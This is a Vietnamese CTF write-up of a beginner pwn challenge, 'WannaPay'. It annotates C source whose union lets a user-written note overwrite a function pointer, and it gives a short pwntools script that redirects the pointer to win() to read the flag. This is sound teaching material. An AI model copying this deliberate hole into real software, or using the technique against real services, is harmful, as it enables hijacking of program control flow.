# WannaPay

### Date: 14/12/2026

---

**Challenge**: hi chat

**Author**: ksan

---

Lần này file tar `wannapay.tar` khi `tar -xf` ra cho hẳn 4 file: `chall`, `chall.c`, `Dockerfile`, và `flag.txt`.

(Spoiler: Bịp ấy, `Dockerfile` cho sợ thôi chứ chả dùng đâu).

`cat flag.txt` trong 0.12 giây khi mới extract files ra (thói quen) cho ta biết nó chỉ ở đó làm một cái fake local flag thôi. Sad :<

Như thường lệ, `chmod` và `checksec`.

```sh
$ chmod 777 ./chall
$ checksec ./chall
[*] '/home/redlotus/wannagame/pwn/hi/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```
Oh, có thêm 2 cái mới:
- `SHSTK (Shadow Stack)`: Khi `call` một function nào đấy thì CPU sẽ đẩy nó vào stack, nhưng nếu có `SHSTK` thì nó sẽ đẩy thêm vào shadow stack, khi `ret` thì nó sẽ kiểm tra address trên stack có trùng khớp với trên shadow stack hay không.
- `IBT (Indirect Branch Tracking)`: Nếu có `IBT` thì khi `call` hoặc `jmp` đến đâu, thứ đầu tiên nó phải chạm là `endbr64`.

Nhưng mà có `No PIE` và `Not Stripped` là ngon lắm rồi.

Giờ ta xem source code `chall.c`.

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>

typedef void (*task_fn)(void);

enum slot_kind { SLOT_EMPTY = 0, SLOT_NOTE = 1, SLOT_HANDLER = 2 };

struct wallet {
    long balance;
    int  state;
/* Giảng tí lý thuyết: 
   - Union này nghĩa là tất cả các biến trong nó đều 
   sống chung một vùng nhớ và bắt đầu chung một address. 
   - Union lấy kích thước vùng nhớ theo biến có size 
   lớn nhất.

   Cả char note[8] và task_fn handler (theo amd64)
   đều có 8 bytes nên size của union là 8                 */
      |
      v
    union {
        char    note[8];
        task_fn handler;
    } slot;
};

static struct wallet w;

void win(void) { <------------- // Our obvious goal
    char buf[128];
    FILE *f = fopen("/flag.txt", "r");
    if (!f) {
        puts("[!] /flag.txt is missing on the server. Please contact an admin.");
        return;
    }
    memset(buf, 0, sizeof buf);
    fread(buf, 1, sizeof buf - 1, f);
    fclose(f);
    printf("%s", buf);
    fflush(stdout);
}

static void greet(void) {
    puts("[*] Task done. Thanks for banking with WannaPay!");
}

static int menu(void) {
    char line[32];
    puts("");
    puts("==== WannaPay :: Freshman Wallet ====");
    puts(" 1. Write note");
    puts(" 2. Run task handler");
    puts(" 3. Check balance");
    puts(" 0. Logout");
    printf("> ");
    fflush(stdout);
    if (!fgets(line, sizeof line, stdin)) exit(0);
    return atoi(line);
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    w.balance      = 1000; <----------- // W money
    w.state        = SLOT_HANDLER;
    w.slot.handler = greet; <---------- // w.slot.note = [0x4E, 0x13, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00]
                                        // vì greet == 0x0040134E, ngược lại do lil-edian

    puts("Internal e-wallet for freshmen.");
    puts("To save precious RAM, your note and your task handler share the");
    puts("same storage slot. Handle with care!");

    for (;;) {
        switch (menu()) {
        case 1:
            printf("Enter note (up to 8 bytes): ");
            fflush(stdout);
            read(0, w.slot.note, 8); <------------- /* Có thể để address win vào đây rồi sau đó */ ---|
            w.state = SLOT_NOTE;                                                                      |
            puts("[*] Note saved.");                                                                  |
            break;                                                                                    |
        case 2:                                                                                       |
            puts("[*] Dispatching task handler...");                                                  |
            w.slot.handler(); <-------------------- /* Chạy function */ ------------------------------|
            break;
                      // ignore below
                              |
                              v
        case 3:
            printf("[*] Balance: %ld WannaCoin\n", w.balance);
            break;
        case 0:
            puts("Bye!");
            return 0;
        default:
            puts("[!] Unknown option.");
            break;
        }
    }
}
```

Damn, đây chỉ là một bài `ret2win` qua function pointer thôi.

```py
from pwn import *

e = ELF("./chall")
r = ROP(e)
io = process(e.path)

io.sendline(b'1')
io.send(p64(e.symbols['win']))
io.sendline(b'2')

io.interactive()
```

```sh
$python3 p.py
[*] '/home/redlotus/wannagame/pwn/hi/chall'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
[*] Loaded 5 cached gadgets for './chall'
[+] Starting local process '/home/redlotus/wannagame/pwn/hi/chall': pid 52755
[*] Switching to interactive mode
Internal e-wallet for freshmen.
To save precious RAM, your note and your task handler share the
same storage slot. Handle with care!

==== WannaPay :: Freshman Wallet ====
 1. Write note
 2. Run task handler
 3. Check balance
 0. Logout
> Enter note (up to 8 bytes): [*] Note saved.

==== WannaPay :: Freshman Wallet ====
 1. Write note
 2. Run task handler
 3. Check balance
 0. Logout
> [*] Dispatching task handler...
[!] /flag.txt is missing on the server. Please contact an admin. <----------------------- # Rồi chỉ cần nối remote nữa thôi là xong

==== WannaPay :: Freshman Wallet ====
 1. Write note
 2. Run task handler
 3. Check balance
 0. Logout
> $
```

Vẫn như cũ, `io = remote(HOST, PORT)` nữa thôi là có được flag.

Flag: `W1{un10n_sl0t_c0nfus10n_pwn3d_th3_w4ll3t}`

### Trivia

Lần đầu tương tác với `docker` nên ở event mình hơi ngáo ngơ chút...

À mà có dùng `docker` trong bài này làm cái gì đâu. Man wtf thấy `docker` nên mình tưởng đáng sợ lắm, hóa ra chỉ là `ret2win` (với function pointer) thôi...